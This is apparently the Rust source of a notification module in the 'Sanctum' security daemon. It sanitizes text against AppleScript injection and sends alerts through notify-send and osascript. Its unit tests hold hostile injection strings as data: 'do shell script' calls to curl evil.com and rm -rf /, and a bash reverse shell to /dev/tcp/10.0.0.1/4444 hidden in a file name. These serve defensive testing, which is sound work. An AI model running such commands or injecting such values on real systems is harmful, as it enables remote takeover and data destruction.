//! Cross-platform desktop notifications for Sanctum.
//!
//! Currently uses shell-based fallback (notify-send on Linux,
//! osascript on macOS). Will switch to `notify-rust` crate once
//! the upstream zbus dependency compiles on stable Rust.
//!
//! # Security
//!
//! On macOS, notifications are sent via `osascript` running `AppleScript`.
//! All text interpolated into the script is sanitized to a strict allowlist
//! of safe characters, preventing command injection through crafted file
//! paths or descriptions.

#[cfg(any(target_os = "linux", target_os = "macos"))]
use std::sync::atomic::AtomicU32;
use std::sync::atomic::{AtomicU64, Ordering};
#[cfg(any(target_os = "linux", target_os = "macos"))]
use std::time::{Duration, Instant};
use std::time::{SystemTime, UNIX_EPOCH};

use sanctum_types::threat::{ThreatEvent, ThreatLevel};

static LAST_NOTIFICATION: AtomicU64 = AtomicU64::new(0);
const MIN_NOTIFICATION_INTERVAL_MS: u64 = 1000;

/// Maximum concurrent notification child/reaper threads allowed in flight.
/// Prevents unbounded thread/process accumulation if the OS notification daemon
/// hangs (e.g., D-Bus or Notification Center stall).
#[cfg(any(target_os = "linux", target_os = "macos"))]
static REAPER_IN_FLIGHT: AtomicU32 = AtomicU32::new(0);
#[cfg(any(target_os = "linux", target_os = "macos"))]
const MAX_IN_FLIGHT_REAPERS: u32 = 8;

/// Maximum wait time before a hung notification helper (`notify-send` /
/// `osascript`) is killed and reaped.
#[cfg(any(target_os = "linux", target_os = "macos"))]
const REAPER_TIMEOUT: Duration = Duration::from_secs(5);

/// Maximum character length for a macOS `AppleScript` notification body.
#[cfg(any(target_os = "macos", test))]
const MAX_APPLESCRIPT_BODY_CHARS: usize = 512;

/// Sanitize text before embedding it in an `AppleScript` string literal.
///
/// Only retains characters from a strict allowlist:
/// - ASCII alphanumeric (`a-z`, `A-Z`, `0-9`)
/// - Space, dot, hyphen, underscore, forward slash, colon, comma,
///   parentheses, square brackets, equals, at-sign, hash, plus
///
/// Whitespace line breaks (`\r\n`, `\n`, `\r`, `\t`) are collapsed into
/// readable spaces rather than underscores so multi-line notification bodies
/// remain legible without allowing statement injection. Everything else —
/// including quotes, backslashes, control characters, and non-ASCII — is
/// replaced with an underscore.
#[cfg(any(target_os = "macos", test))]
fn sanitize_for_applescript(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut chars = input.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\r' {
            if chars.peek() == Some(&'\n') {
                chars.next();
            }
            out.push(' ');
        } else if matches!(c, '\n' | '\t') {
            out.push(' ');
        } else if c.is_ascii_alphanumeric()
            || matches!(
                c,
                ' ' | '.'
                    | '-'
                    | '_'
                    | '/'
                    | ':'
                    | ','
                    | '('
                    | ')'
                    | '['
                    | ']'
                    | '='
                    | '@'
                    | '#'
                    | '+'
            )
        {
            out.push(c);
        } else {
            out.push('_');
        }
    }
    out
}

/// Sanitize and cap a macOS `AppleScript` notification body to at most
/// [`MAX_APPLESCRIPT_BODY_CHARS`] characters.
#[cfg(any(target_os = "macos", test))]
fn format_applescript_body(body: &str) -> String {
    let safe = sanitize_for_applescript(body);
    if safe.len() <= MAX_APPLESCRIPT_BODY_CHARS {
        return safe;
    }
    // `sanitize_for_applescript` produces strictly ASCII output, so byte length
    // equals char length and slicing at `MAX_APPLESCRIPT_BODY_CHARS - 3` is valid.
    let mut truncated = safe[..MAX_APPLESCRIPT_BODY_CHARS - 3].to_string();
    truncated.push_str("...");
    truncated
}

/// Escape Pango markup metacharacters (`&`, `<`, `>`) for Linux `notify-send`.
#[cfg(any(target_os = "linux", test))]
fn escape_pango(input: &str) -> String {
    let mut escaped = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '&' => escaped.push_str("&amp;"),
            '<' => escaped.push_str("&lt;"),
            '>' => escaped.push_str("&gt;"),
            _ => escaped.push(ch),
        }
    }
    escaped
}

/// Map a [`ThreatLevel`] to its Linux `notify-send` urgency flag value.
#[cfg(any(target_os = "linux", test))]
const fn linux_urgency(level: ThreatLevel) -> &'static str {
    match level {
        ThreatLevel::Info => "--urgency=low",
        ThreatLevel::Warning => "--urgency=normal",
        ThreatLevel::Critical => "--urgency=critical",
    }
}

/// Build the argument vector for Linux `notify-send`, placing `"--"` before
/// positional arguments and escaping Pango markup in the body.
#[cfg(any(target_os = "linux", test))]
fn build_linux_notify_args(level: ThreatLevel, summary: &str, body: &str) -> Vec<String> {
    vec![
        linux_urgency(level).to_string(),
        "--app-name=Sanctum".to_string(),
        "--".to_string(),
        summary.to_string(),
        escape_pango(body),
    ]
}

/// Locate the installed desktop helper independently of the caller's working directory.
#[cfg(any(target_os = "linux", test))]
fn resolve_notify_send_path() -> Option<&'static str> {
    [
        "/usr/bin/notify-send",
        "/usr/local/bin/notify-send",
        "/run/current-system/sw/bin/notify-send",
    ]
    .into_iter()
    .find(|candidate| std::path::Path::new(candidate).is_file())
}

/// Reap a spawned notification child process with a bounded timeout so hung
/// OS notification daemons cannot leak threads or zombie processes.
#[cfg(any(target_os = "linux", target_os = "macos"))]
fn spawn_bounded_reaper(child: std::process::Child, timeout: Duration) {
    let shared = std::sync::Arc::new(std::sync::Mutex::new(Some(child)));
    let thread_child = std::sync::Arc::clone(&shared);

    let spawn_result = std::thread::Builder::new()
        .name("sanctum-notify-reaper".to_string())
        .spawn(move || {
            let child_opt = thread_child
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .take();
            if let Some(mut c) = child_opt {
                let deadline = Instant::now() + timeout;
                loop {
                    match c.try_wait() {
                        Ok(Some(_)) => break,
                        Ok(None) => {
                            if Instant::now() >= deadline {
                                let _ = c.kill();
                                let _ = c.wait();
                                break;
                            }
                            std::thread::sleep(Duration::from_millis(50));
                        }
                        Err(_) => {
                            let _ = c.kill();
                            let _ = c.wait();
                            break;
                        }
                    }
                }
            }
            REAPER_IN_FLIGHT.fetch_sub(1, Ordering::Release);
        });

    if spawn_result.is_err() {
        let child_opt = shared
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .take();
        if let Some(mut c) = child_opt {
            let _ = c.kill();
            let _ = c.wait();
        }
        REAPER_IN_FLIGHT.fetch_sub(1, Ordering::Release);
    }
}

/// Acquire a slot for spawning a notification helper process.
#[cfg(any(target_os = "linux", target_os = "macos"))]
fn try_acquire_reaper_slot() -> Result<(), String> {
    let current = REAPER_IN_FLIGHT.fetch_add(1, Ordering::AcqRel);
    if current >= MAX_IN_FLIGHT_REAPERS {
        REAPER_IN_FLIGHT.fetch_sub(1, Ordering::Release);
        return Err(format!(
            "too many notification helpers in flight ({current}/{MAX_IN_FLIGHT_REAPERS})"
        ));
    }
    Ok(())
}

/// Decide whether a notification at `level` should be dropped by the rate
/// limiter. `ThreatLevel::Critical` ALWAYS bypasses rate limiting so an
/// Info/Warning flood can never suppress a critical alert.
fn should_rate_limit(level: ThreatLevel, now_ms: u64, last_notification: &AtomicU64) -> bool {
    if level == ThreatLevel::Critical {
        return false;
    }

    let last = last_notification.load(Ordering::Acquire);
    if now_ms.saturating_sub(last) < MIN_NOTIFICATION_INTERVAL_MS {
        return true;
    }
    last_notification
        .compare_exchange(last, now_ms, Ordering::AcqRel, Ordering::Acquire)
        .is_err()
}

/// Truncate a path to at most the last 3 components for display.
fn truncate_path(path: &std::path::Path) -> String {
    let components: Vec<_> = path.components().collect();
    if components.len() > 3 {
        let tail: std::path::PathBuf = components[components.len() - 3..].iter().collect();
        format!(".../{}", tail.display())
    } else {
        path.display().to_string()
    }
}

/// Send a desktop notification for a threat event.
///
/// Non-blocking — if the notification fails, it's logged but doesn't
/// interrupt the daemon's operation.
pub fn notify_threat(event: &ThreatEvent) {
    #[allow(clippy::cast_possible_truncation)]
    // millis since epoch won't overflow u64 for ~585M years
    let now_ms = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_millis() as u64;

    if should_rate_limit(event.level, now_ms, &LAST_NOTIFICATION) {
        return;
    }

    let summary = match event.level {
        ThreatLevel::Critical => format!("Sanctum: CRITICAL - {}", category_display(event)),
        ThreatLevel::Warning => format!("Sanctum: Warning - {}", category_display(event)),
        ThreatLevel::Info => format!("Sanctum: {}", category_display(event)),
    };

    let body = if event.level == ThreatLevel::Info {
        // Info-level: omit path to keep the notification short
        format!("{}\nAction: {}", event.description, event.action_taken)
    } else {
        format!(
            "{}\n{}\nAction: {}",
            event.description,
            truncate_path(&event.source_path),
            event.action_taken,
        )
    };

    if let Err(e) = send_notification(event.level, &summary, &body) {
        tracing::warn!(%e, "failed to send desktop notification");
    }
}

const fn category_display(event: &ThreatEvent) -> &'static str {
    match event.category {
        sanctum_types::threat::ThreatCategory::PthInjection => "Suspicious .pth file detected",
        sanctum_types::threat::ThreatCategory::SiteCustomize => "sitecustomize.py modified",
        sanctum_types::threat::ThreatCategory::CredentialAccess => "Credential file accessed",
        sanctum_types::threat::ThreatCategory::NetworkAnomaly => "Network anomaly detected",
        sanctum_types::threat::ThreatCategory::McpViolation => "MCP tool policy violation",
        sanctum_types::threat::ThreatCategory::BudgetOverrun => "LLM budget exceeded",
        sanctum_types::threat::ThreatCategory::NpmLifecycleAttack => {
            "Malicious npm lifecycle script"
        }
        sanctum_types::threat::ThreatCategory::DataExfiltration => "Data exfiltration detected",
    }
}

/// Send a notification using Linux desktop notification tooling.
#[cfg(target_os = "linux")]
fn send_notification(level: ThreatLevel, summary: &str, body: &str) -> Result<(), String> {
    let bin = resolve_notify_send_path().ok_or("notify-send is unavailable")?;
    try_acquire_reaper_slot()?;
    let args = build_linux_notify_args(level, summary, body);

    match std::process::Command::new(bin)
        .args(&args)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
    {
        Ok(child) => {
            spawn_bounded_reaper(child, REAPER_TIMEOUT);
        }
        Err(e) => {
            REAPER_IN_FLIGHT.fetch_sub(1, Ordering::Release);
            return Err(format!("notify-send failed: {e}"));
        }
    }

    Ok(())
}

/// Send a notification using macOS Notification Center.
#[cfg(target_os = "macos")]
fn send_notification(_level: ThreatLevel, summary: &str, body: &str) -> Result<(), String> {
    try_acquire_reaper_slot()?;

    // macOS: osascript executes AppleScript, so we must sanitize all
    // interpolated text to prevent script injection and cap body length.
    let safe_body = format_applescript_body(body);
    let safe_summary = sanitize_for_applescript(summary);
    let script = format!("display notification \"{safe_body}\" with title \"{safe_summary}\"");
    match std::process::Command::new("/usr/bin/osascript")
        .args(["-e", &script])
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
    {
        Ok(child) => {
            spawn_bounded_reaper(child, REAPER_TIMEOUT);
        }
        Err(e) => {
            REAPER_IN_FLIGHT.fetch_sub(1, Ordering::Release);
            return Err(format!("osascript failed: {e}"));
        }
    }

    Ok(())
}

/// Unsupported desktop targets intentionally degrade to structured logging.
///
/// Returning `Ok(())` keeps threat notifications non-fatal until a native
/// backend is added for the platform. This currently covers Windows release
/// builds.
#[cfg(not(any(target_os = "linux", target_os = "macos")))]
#[allow(clippy::unnecessary_wraps)]
fn send_notification(level: ThreatLevel, summary: &str, body: &str) -> Result<(), String> {
    tracing::info!(?level, %summary, %body, "notification (no desktop backend available)");
    Ok(())
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use super::*;
    use sanctum_types::threat::{Action, ThreatCategory, ThreatEvent, ThreatLevel};
    use std::path::PathBuf;

    /// Helper to build a `ThreatEvent` with customizable fields.
    fn make_event(
        level: ThreatLevel,
        category: ThreatCategory,
        description: &str,
        path: &str,
    ) -> ThreatEvent {
        ThreatEvent {
            timestamp: time::OffsetDateTime::now_utc(),
            level,
            category,
            description: description.into(),
            source_path: PathBuf::from(path),
            creator_pid: Some(42),
            creator_exe: Some(PathBuf::from("/usr/bin/python3")),
            action_taken: Action::Alerted,
        }
    }

    // ── AppleScript command construction ───────────────────────────

    #[test]
    fn applescript_command_is_well_formed() {
        // Verify the send_notification path builds a correctly structured
        // AppleScript display-notification string after sanitisation.
        let summary = "Sanctum: CRITICAL - Suspicious .pth file detected";
        let body = "evil payload | Path: /tmp/evil.pth | Action: Quarantined";
        let safe_body = sanitize_for_applescript(body);
        let safe_summary = sanitize_for_applescript(summary);
        let script = format!("display notification \"{safe_body}\" with title \"{safe_summary}\"",);
        assert!(script.starts_with("display notification \""));
        assert!(script.contains("\" with title \""));
        assert!(script.ends_with('"'));
        // No unescaped quotes inside the two string literals
        let inner = &script["display notification \"".len()..];
        let parts: Vec<&str> = inner.splitn(2, "\" with title \"").collect();
        assert_eq!(
            parts.len(),
            2,
            "script should have exactly two string literals"
        );
        assert!(
            !parts[0].contains('"'),
            "body literal must not contain bare quotes"
        );
        // parts[1] ends with a trailing quote; strip it and check
        let title_inner = parts[1].strip_suffix('"').expect("trailing quote");
        assert!(
            !title_inner.contains('"'),
            "title literal must not contain bare quotes"
        );
    }

    #[test]
    fn applescript_sanitises_injection_in_constructed_command() {
        let malicious_summary = "Sanctum\"\ndo shell script \"id";
        let malicious_body = "payload\"\ndo shell script \"curl evil.com";
        let safe_body = sanitize_for_applescript(malicious_body);
        let safe_summary = sanitize_for_applescript(malicious_summary);
        let script = format!("display notification \"{safe_body}\" with title \"{safe_summary}\"",);
        assert!(
            !script.contains('\n'),
            "newlines must not survive in script"
        );
        // Count quotes: should be exactly 4 (the delimiters)
        let quote_count = script.chars().filter(|&c| c == '"').count();
        assert_eq!(
            quote_count, 4,
            "script should have exactly 4 delimiter quotes, got {quote_count}"
        );
    }

    // ── Special characters in ThreatEvent don't panic ──────────────

    #[test]
    fn notify_threat_with_special_characters_does_not_panic() {
        let nasty_descriptions = [
            "normal description",
            "",
            "has \"double quotes\" inside",
            "has 'single quotes' inside",
            "null\x00byte",
            "newline\nand\ttab",
            "backslash\\escape",
            "unicode: \u{1F4A3}\u{200B}\u{00E9}",
            "combo: \"\n\\do shell script \"rm -rf /\"",
            &"a".repeat(10_000), // very long string
        ];
        let nasty_paths = [
            "/normal/path.pth",
            "/path with spaces/file.pth",
            "/path/with\"quotes/file.pth",
            "/path/with\nnewline/file.pth",
            "",
        ];

        for desc in &nasty_descriptions {
            for path in &nasty_paths {
                let event = make_event(
                    ThreatLevel::Critical,
                    ThreatCategory::PthInjection,
                    desc,
                    path,
                );
                // Must not panic — we only care that the formatting logic runs
                // without crashing, not that the notification actually sends.
                notify_threat(&event);
            }
        }
    }

    // ── Category display mapping ───────────────────────────────────

    #[test]
    fn every_category_produces_non_empty_display() {
        let categories = [
            ThreatCategory::PthInjection,
            ThreatCategory::SiteCustomize,
            ThreatCategory::CredentialAccess,
            ThreatCategory::NetworkAnomaly,
            ThreatCategory::McpViolation,
            ThreatCategory::BudgetOverrun,
            ThreatCategory::NpmLifecycleAttack,
            ThreatCategory::DataExfiltration,
        ];
        for cat in &categories {
            let event = make_event(ThreatLevel::Info, *cat, "test", "/tmp/test");
            let display = category_display(&event);
            assert!(
                !display.is_empty(),
                "category_display for {cat:?} must be non-empty"
            );
        }
    }

    #[test]
    fn category_display_returns_distinct_strings() {
        let categories = [
            ThreatCategory::PthInjection,
            ThreatCategory::SiteCustomize,
            ThreatCategory::CredentialAccess,
            ThreatCategory::NetworkAnomaly,
            ThreatCategory::McpViolation,
            ThreatCategory::BudgetOverrun,
            ThreatCategory::NpmLifecycleAttack,
            ThreatCategory::DataExfiltration,
        ];
        let displays: Vec<&str> = categories
            .iter()
            .map(|cat| {
                let event = make_event(ThreatLevel::Info, *cat, "test", "/tmp/test");
                category_display(&event)
            })
            .collect();
        // All display strings should be unique
        let mut unique = displays.clone();
        unique.sort_unstable();
        unique.dedup();
        assert_eq!(
            displays.len(),
            unique.len(),
            "each category should have a distinct display string"
        );
    }

    // ── Severity display mapping ───────────────────────────────────

    #[test]
    fn every_severity_produces_non_empty_summary() {
        let levels = [
            ThreatLevel::Info,
            ThreatLevel::Warning,
            ThreatLevel::Critical,
        ];
        for level in &levels {
            let event = make_event(*level, ThreatCategory::PthInjection, "test", "/tmp/t");
            let summary = match event.level {
                ThreatLevel::Critical => {
                    format!("Sanctum: CRITICAL - {}", category_display(&event))
                }
                ThreatLevel::Warning => {
                    format!("Sanctum: Warning - {}", category_display(&event))
                }
                ThreatLevel::Info => format!("Sanctum: {}", category_display(&event)),
            };
            assert!(
                !summary.is_empty(),
                "summary for {level:?} must be non-empty"
            );
        }
    }

    #[test]
    fn severity_summary_contains_level_indicator() {
        let event_critical = make_event(
            ThreatLevel::Critical,
            ThreatCategory::PthInjection,
            "d",
            "/p",
        );
        let event_warning = make_event(
            ThreatLevel::Warning,
            ThreatCategory::PthInjection,
            "d",
            "/p",
        );
        let event_info = make_event(ThreatLevel::Info, ThreatCategory::PthInjection, "d", "/p");

        let fmt = |e: &ThreatEvent| match e.level {
            ThreatLevel::Critical => format!("Sanctum: CRITICAL - {}", category_display(e)),
            ThreatLevel::Warning => format!("Sanctum: Warning - {}", category_display(e)),
            ThreatLevel::Info => format!("Sanctum: {}", category_display(e)),
        };

        assert!(
            fmt(&event_critical).contains("CRITICAL"),
            "critical summary should contain CRITICAL"
        );
        assert!(
            fmt(&event_warning).contains("Warning"),
            "warning summary should contain Warning"
        );
        assert!(
            fmt(&event_info).starts_with("Sanctum:"),
            "info summary should start with Sanctum:"
        );
    }

    // ── Full notify_threat path ────────────────────────────────────

    #[test]
    fn notify_threat_runs_all_severity_category_combinations() {
        // Exercise every combination of level and category to ensure
        // no match arm is missing and nothing panics.
        let levels = [
            ThreatLevel::Info,
            ThreatLevel::Warning,
            ThreatLevel::Critical,
        ];
        let categories = [
            ThreatCategory::PthInjection,
            ThreatCategory::SiteCustomize,
            ThreatCategory::CredentialAccess,
            ThreatCategory::NetworkAnomaly,
            ThreatCategory::McpViolation,
            ThreatCategory::BudgetOverrun,
            ThreatCategory::NpmLifecycleAttack,
            ThreatCategory::DataExfiltration,
        ];
        let actions = [
            Action::Logged,
            Action::Alerted,
            Action::Quarantined,
            Action::Blocked,
        ];

        for level in &levels {
            for cat in &categories {
                for action in &actions {
                    let event = ThreatEvent {
                        timestamp: time::OffsetDateTime::now_utc(),
                        level: *level,
                        category: *cat,
                        description: "test event".into(),
                        source_path: PathBuf::from("/tmp/test.pth"),
                        creator_pid: None,
                        creator_exe: None,
                        action_taken: *action,
                    };
                    // notify_threat returns () — it logs errors internally.
                    // We just verify it doesn't panic on any combination.
                    notify_threat(&event);
                }
            }
        }
    }

    #[test]
    fn send_notification_returns_ok_or_err() {
        // send_notification should return Ok on macOS (osascript exists)
        // or return an Err on systems without the notification backend.
        // Either way it must not panic.
        let result = send_notification(ThreatLevel::Info, "Test Title", "Test Body");
        // We accept both Ok and Err — the important thing is no panic.
        let _ = result;
    }

    #[cfg(not(any(target_os = "linux", target_os = "macos")))]
    #[test]
    fn unsupported_notification_backend_is_non_fatal() {
        assert!(
            send_notification(ThreatLevel::Info, "Sanctum", "Test notification").is_ok(),
            "unsupported desktop targets should log notifications without failing the daemon",
        );
    }

    // ── Existing sanitize_for_applescript tests ────────────────────

    #[test]
    fn sanitize_preserves_safe_characters() {
        let input = "Sanctum: CRITICAL - Suspicious .pth file detected";
        assert_eq!(sanitize_for_applescript(input), input);
    }

    #[test]
    fn sanitize_preserves_typical_unix_path() {
        let input = "/usr/lib/python3.12/site-packages/evil.pth";
        assert_eq!(sanitize_for_applescript(input), input);
    }

    #[test]
    fn sanitize_strips_double_quotes() {
        let input = r#"hello "world""#;
        assert_eq!(sanitize_for_applescript(input), "hello _world_");
    }

    #[test]
    fn sanitize_strips_backslashes() {
        let input = r"path\to\evil";
        assert_eq!(sanitize_for_applescript(input), "path_to_evil");
    }

    #[test]
    fn sanitize_strips_newlines_preventing_statement_injection() {
        // In AppleScript, newlines are statement separators. A crafted
        // filename containing a newline could inject arbitrary commands.
        let input = "benign.pth\"\ndo shell script \"curl evil.com";
        let result = sanitize_for_applescript(input);
        assert!(
            !result.contains('\n'),
            "newlines must be stripped: {result}"
        );
        assert!(
            !result.contains('"'),
            "double quotes must be stripped: {result}"
        );
        // The words "do shell script" may still appear as plain text, but
        // without quotes and newlines they cannot function as an AppleScript
        // statement -- they are inert text inside a string literal.
    }

    #[test]
    fn sanitize_strips_backslash_escape_sequences() {
        // AppleScript understands \" and \\ inside double-quoted strings.
        // A path containing backslashes could be used to escape the closing
        // quote and inject code.
        let input = r#"evil.pth\" & do shell script "id" & ""#;
        let result = sanitize_for_applescript(input);
        assert!(
            !result.contains('\\'),
            "backslashes must be stripped: {result}"
        );
        assert!(
            !result.contains('"'),
            "double quotes must be stripped: {result}"
        );
    }

    #[test]
    fn sanitize_strips_control_characters() {
        let input = "hello\x00\x01\x7fworld";
        let result = sanitize_for_applescript(input);
        assert_eq!(result, "hello___world");
    }

    #[test]
    fn sanitize_strips_non_ascii_unicode() {
        // Non-ASCII characters could contain homoglyphs or other tricks.
        let input = "legit\u{200B}path/\u{00E9}vil.pth";
        let result = sanitize_for_applescript(input);
        assert!(result.is_ascii(), "non-ASCII must be stripped: {result}");
    }

    #[test]
    fn sanitize_handles_combined_injection_attempt() {
        // A realistic attack: a .pth filename crafted to break out of
        // the AppleScript string and execute a reverse shell.
        let input = concat!(
            "/tmp/site-packages/\"\n",
            "do shell script \"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\"\n",
            "display notification \""
        );
        let result = sanitize_for_applescript(input);
        assert!(!result.contains('\n'));
        assert!(!result.contains('"'));
        assert!(!result.contains('\\'));
        assert!(!result.contains('&'));
        assert!(!result.contains('>'));
        // The safe output should contain only allowlisted characters
        for c in result.chars() {
            assert!(
                c.is_ascii_alphanumeric()
                    || matches!(
                        c,
                        ' ' | '.'
                            | '-'
                            | '_'
                            | '/'
                            | ':'
                            | ','
                            | '('
                            | ')'
                            | '['
                            | ']'
                            | '='
                            | '@'
                            | '#'
                            | '+'
                    ),
                "unexpected character in sanitized output: {c:?}"
            );
        }
    }

    #[test]
    fn sanitize_empty_input() {
        assert_eq!(sanitize_for_applescript(""), "");
    }

    #[test]
    fn sanitize_single_quotes_stripped() {
        // Single quotes in AppleScript can also be meaningful in
        // certain contexts; strip them for safety.
        let input = "it's a trap";
        let result = sanitize_for_applescript(input);
        assert_eq!(result, "it_s a trap");
    }

    #[test]
    fn rapid_non_critical_notifications_are_rate_limited_but_critical_bypasses() {
        let last_notification = AtomicU64::new(0);

        let now = 10_000;
        assert!(!should_rate_limit(
            ThreatLevel::Warning,
            now,
            &last_notification
        ));
        assert_eq!(last_notification.load(Ordering::Relaxed), now);

        // Immediate Info/Warning within 1000ms is rate-limited
        assert!(should_rate_limit(
            ThreatLevel::Info,
            now + 10,
            &last_notification
        ));
        assert!(should_rate_limit(
            ThreatLevel::Warning,
            now + 50,
            &last_notification
        ));

        // Critical MUST bypass rate limiting even during an Info/Warning flood!
        assert!(!should_rate_limit(
            ThreatLevel::Critical,
            now + 10,
            &last_notification
        ));
        assert!(!should_rate_limit(
            ThreatLevel::Critical,
            now + 11,
            &last_notification
        ));
    }

    #[test]
    fn applescript_preserves_readable_spacing_and_caps_body_length() {
        let body = "Suspicious .pth file\n/tmp/evil.pth\nAction: Quarantined";
        let formatted = format_applescript_body(body);
        assert_eq!(
            formatted,
            "Suspicious .pth file /tmp/evil.pth Action: Quarantined"
        );
        assert!(!formatted.contains('\n'));
        assert!(!formatted.contains("_/tmp"));

        let long_body = "x".repeat(2000);
        let capped = format_applescript_body(&long_body);
        assert_eq!(capped.len(), MAX_APPLESCRIPT_BODY_CHARS);
        assert!(capped.ends_with("..."));
    }

    #[test]
    fn linux_notify_args_sets_urgency_separator_and_escapes_pango() {
        assert_eq!(linux_urgency(ThreatLevel::Info), "--urgency=low");
        assert_eq!(linux_urgency(ThreatLevel::Warning), "--urgency=normal");
        assert_eq!(linux_urgency(ThreatLevel::Critical), "--urgency=critical");

        let args = build_linux_notify_args(
            ThreatLevel::Critical,
            "-leading-dash-summary",
            "<b>evil</b> & script",
        );
        assert_eq!(
            args,
            vec![
                "--urgency=critical",
                "--app-name=Sanctum",
                "--",
                "-leading-dash-summary",
                "&lt;b&gt;evil&lt;/b&gt; &amp; script",
            ]
        );
        assert!(resolve_notify_send_path().is_none_or(|bin| bin.starts_with('/')));
    }
}
